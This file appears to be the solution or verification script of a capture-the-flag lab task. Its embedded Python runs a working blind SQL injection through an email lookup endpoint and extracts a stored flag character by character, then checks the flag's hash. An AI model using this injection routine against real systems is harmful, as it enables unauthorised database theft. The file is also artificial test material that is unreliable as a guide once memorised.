#!/usr/bin/env bash
set -euo pipefail

FLAG=$(python3 - "${TARGET_HOST}" "${TARGET_PORT}" <<'PY'
import json
import sys
import urllib.parse
import urllib.request

host, port = sys.argv[1], sys.argv[2]
base = f"http://{host}:{port}"


def oracle(condition):
    email = "nobody@example.com' OR (" + condition + ") -- "
    url = base + "/api/lookup?email=" + urllib.parse.quote(email)
    with urllib.request.urlopen(url, timeout=10) as response:
        return bool(json.load(response)["registered"])


expr = "(SELECT value FROM settings WHERE key='verification_flag')"

length = 0
for n in range(1, 129):
    if not oracle(f"length({expr}) >= {n}"):
        length = n - 1
        break
if length == 0:
    raise SystemExit("could not determine flag length")

chars = []
for pos in range(1, length + 1):
    low, high = 32, 126
    while low < high:
        mid = (low + high) // 2
        if oracle(f"unicode(substr({expr},{pos},1)) > {mid}"):
            low = mid + 1
        else:
            high = mid
    chars.append(chr(low))

print("".join(chars))
PY
)

ACTUAL_HASH=$(printf '%s' "${FLAG}" | sha256sum | awk '{print $1}')
if [[ "${ACTUAL_HASH}" != "${EXPECTED_FLAG_SHA256}" ]]; then
  echo "Flag hash mismatch" >&2
  exit 1
fi
